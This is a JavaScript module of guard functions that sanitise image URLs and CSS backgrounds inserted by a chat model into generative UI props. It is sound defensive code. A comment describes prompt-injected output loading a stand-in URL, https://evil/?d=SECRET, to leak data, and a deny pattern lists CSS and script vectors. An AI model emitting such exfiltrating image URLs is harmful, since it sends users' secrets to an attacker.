/**
 * Guards for values the model puts into generative UI props that end up in
 * attributes or inline styles. Text content is escaped by React and the
 * Markdown component renders without raw HTML, so only URL-bearing and
 * CSS-bearing props need checking.
 */

const SAFE_IMAGE_SCHEMES = ['http:', 'https:'];

/**
 * Returns the image source if it may be loaded; otherwise undefined so
 * nothing is fetched. Same-origin paths and inline images always may. Other
 * http(s) URLs only when the chat renders images (renderImages, the chat's
 * "Render images in responses" setting, off by default): model output can be
 * shaped by prompt injection, and loading https://evil/?d=SECRET would send
 * data to that host (C-M7).
 */
export const safeImageSrc = (src, { renderImages = false } = {}) => {
  if (typeof src !== 'string') return undefined;
  const value = src.trim();
  if (!value) return undefined;
  if (/^data:image\/(png|jpeg|jpg|gif|webp|svg\+xml);base64,/i.test(value)) return value;
  const here = typeof window !== 'undefined' ? window.location : undefined;
  if (value.startsWith('/')) {
    // A path: resolved as the browser will, so "//host", "/\\host" and
    // ones with stripped tabs or newlines cannot reach another origin.
    try {
      return here && new URL(value, here.href).origin === here.origin ? value : undefined;
    } catch {
      return undefined;
    }
  }
  try {
    const url = new URL(value);
    if (!SAFE_IMAGE_SCHEMES.includes(url.protocol)) return undefined;
    if (renderImages) return value;
    return here && url.origin === here.origin ? value : undefined;
  } catch {
    return undefined;
  }
};

/**
 * Reports whether src is an http(s) URL that safeImageSrc refused only
 * because the chat does not render images: such an image is shown as a link
 * the user can open, never loaded.
 */
export const isExternalImage = (src) => {
  if (typeof src !== 'string') return false;
  try {
    return SAFE_IMAGE_SCHEMES.includes(new URL(src.trim()).protocol);
  } catch {
    return false;
  }
};

/**
 * Accepts colours and gradients for `background`; rejects anything that
 * could fetch or evaluate (url(), image-set(), expression(), var()).
 */
export const safeBackground = (value) => {
  if (typeof value !== 'string') return undefined;
  const v = value.trim();
  if (!v || v.length > 300) return undefined;
  if (/url\s*\(|image-set|expression|javascript:|var\s*\(|@import|\\/i.test(v)) return undefined;
  if (/^[#a-z0-9 ,.%()\-]+$/i.test(v)) return v;
  return undefined;
};

export default { safeImageSrc, isExternalImage, safeBackground };
